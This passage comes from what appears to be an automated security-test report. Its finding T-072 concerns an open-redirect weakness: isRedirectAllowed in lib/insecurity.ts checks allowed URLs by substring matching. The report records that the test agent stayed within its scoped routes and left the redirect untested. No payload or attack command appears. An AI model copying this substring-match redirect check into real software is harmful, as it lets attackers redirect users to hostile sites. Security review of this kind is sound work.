A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-041-input-compiled-as-template-source-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-072"></a>
<details>
<summary>T-072: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding's evidence (lib/insecurity.ts:136) defines isRedirectAllowed with substring matching, and routes/redirect.ts consumes it, but this route is not among the finding's named handlers (POST /rest/memories, GET /api/Users, POST /api/Products, POST /api/Challenges) and the tool repeatedly refused to derive a request to /redirect, stating a source search/declaration is insufficient evidence for deriving a request outside the recorded resource relationship. The context's own unknowns field confirms the redirect route consuming this helper is not in this component's served source. Without an evidenced route for sending 'to' with the marker host, no controlled-redirect test could be executed.
```

**Other observations** (not verified)

```text
lib/insecurity.ts:136 confirms substring-match vulnerability in isRedirectAllowed via url.includes(allowedUrl)
routes/redirect.ts:15 calls security.isRedirectAllowed(toUrl) before res.redirect(toUrl), consistent with the finding's description
derive_request was refused three times when attempting to reach /redirect from this evidence, indicating a missing prerequisite rather than a disproven vulnerability
Derived request: POST /rest/memories, resolved from the source before the test. Reason: server.ts:342 registers it for a handler of lib/insecurity.ts
Derived request: GET /api/Users, resolved from the source before the test. Reason: server.ts:393 registers it for a handler of lib/insecurity.ts
Derived request: POST /api/Products, resolved from the source before the test. Reason: server.ts:399 registers it for a handler of lib/insecurity.ts
Derived request: POST /api/Challenges, resolved from the source before the test. Reason: server.ts:403 registers it for a handler of lib/insecurity.ts
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). lib/insecurity.ts:136 confirmed to use url.includes(allowedUrl) substring matching in isRedirectAllowed, matching the finding's evidence.
QA interpretation from review 1. Step 2 (observed). routes/redirect.ts:15 is the actual handler consuming isRedirectAllowed on query.to before res.redirect, but this route is outside the finding's proof_contract route list.
QA interpretation from review 1. Step 4 (open). derive_request to GET /redirect was repeatedly refused because the route is not among the finding's recorded evidence/contract routes, leaving the reachability of the vulnerable path from an authorized route untested within this variant's scope.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>
